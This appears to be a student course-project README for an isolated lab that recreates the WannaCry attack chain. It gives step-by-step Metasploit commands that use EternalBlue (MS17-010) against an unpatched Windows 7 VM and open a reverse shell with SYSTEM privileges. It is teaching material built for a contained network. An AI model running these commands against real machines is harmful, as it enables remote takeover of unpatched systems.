# CDCI Assignment 1 - Team 10 (WannaCry)
#### Video Demo: https://youtu.be/bvWCdkgR1ZE
#### Description

This project is a hands-on cybersecurity demonstration built for the CDCI course, recreating the **WannaCry** ransomware attack chain in a fully isolated virtual lab. Rather than just describing the EternalBlue/MS17-010 vulnerability in theory, the lab lets you trigger the real exploit against a vulnerable Windows 7 target and observe the full compromise, from initial access to a `NT AUTHORITY\SYSTEM` shell.

The environment is built entirely with open-source tooling: a Kali Linux attacker container (with Metasploit) and a Windows 7 victim machine are connected through an isolated Mininet/Open vSwitch network with no uplink to the outside world, so the exploit can be run safely and repeatably without any risk to real infrastructure.

The goal of this project is to demonstrate, in a controlled setting, how a critical SMB vulnerability can be weaponized into full remote code execution, and to practice building reproducible, scriptable security labs using Docker, QEMU, and software-defined networking.

---

## How It Works

* The lab topology connects two isolated hosts through a standalone OVS switch:
  * `mn.attacker` — a Docker container running Kali Linux with Metasploit Framework (`10.0.0.2/24`)
  * A Windows 7 victim VM running under QEMU, deliberately left unpatched for MS17-010 (`10.0.0.3/24`)
* Setup scripts automate the entire lifecycle: installing dependencies, building the attacker image, preparing the Windows 7 disk image, wiring up the virtual network, and booting both machines.
* Once the lab reports the target's SMB port (445) is open, the attack can be launched from inside the Kali container using the `ms17_010_eternalblue` Metasploit module.
* A successful exploitation attempt returns an interactive, fully privileged remote shell on the victim machine — the same primitive the real WannaCry worm used to propagate.
* A teardown script cleanly tears down the network namespaces, OVS switch, and Docker containers afterward.

---

## Vulnerability Exploited

**MS17-010 / EternalBlue** — a critical remote code execution vulnerability in Microsoft's SMBv1 implementation, patched in March 2017 but famously leveraged a month later by the WannaCry ransomware worm to spread across unpatched Windows machines worldwide. The lab's Windows 7 image intentionally lacks this patch so the vulnerability can be reproduced for educational purposes.

---

## Infrastructure

### Prerequisites
- Ubuntu 24.04 LTS (or higher) VM (minimum 3GB RAM, 25GB free disk space)
- Root/sudo privileges
- Internet access for the initial installation step

### Topology

```
mn.attacker (Docker, Kali + MSF)      Windows 7 VM (QEMU)
10.0.0.2/24                           10.0.0.3/24
      |                                     |
 attacker-eth0                        tap-win7
      |                                     |
      +----------- s1 (OVS) ---------------+
                   (standalone, no uplink)
```

### Step 1: Install Dependencies and Images (Run Once)

This script installs system packages, creates the Python virtual environment, builds the Kali attacker Docker image, and downloads/prepares the Windows 7 VM image.

```bash
sudo bash infrastructure/install.sh
```

### Step 2: Start the Lab

This script builds the Mininet topology, launches the attacker container, boots the Windows VM under QEMU, and waits for port 445 to open.

```bash
sudo bash infrastructure/run.sh --hold
```

Wait until the terminal prints: `Demo ready.`

### Step 3: Execute the Attack

Open a second terminal and launch Metasploit inside the attacker container:

```bash
sudo docker exec -it mn.attacker msfconsole -q
```

Run these exact commands inside Metasploit:

```
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.0.0.3
set PAYLOAD windows/x64/shell/reverse_tcp
set LHOST 10.0.0.2
set LPORT 4444
set GroomAllocations 12
exploit
```

You will receive a `NT AUTHORITY\SYSTEM` command shell.

### Step 4: Teardown

Go back to the first terminal (running `run.sh --hold`) and press `Enter`.

If the script crashed or you need to force a cleanup of the network interfaces and Docker containers:

```bash
sudo bash infrastructure/teardown.sh
```

---

## Notes

* This lab is fully isolated (standalone OVS switch, no uplink) and should only ever be run in a contained environment — never against real or networked machines.
* The Windows 7 image is intentionally unpatched for MS17-010 and should not be reused outside this lab.
* Tested on Ubuntu 24.04 LTS with Docker and QEMU/KVM support enabled.
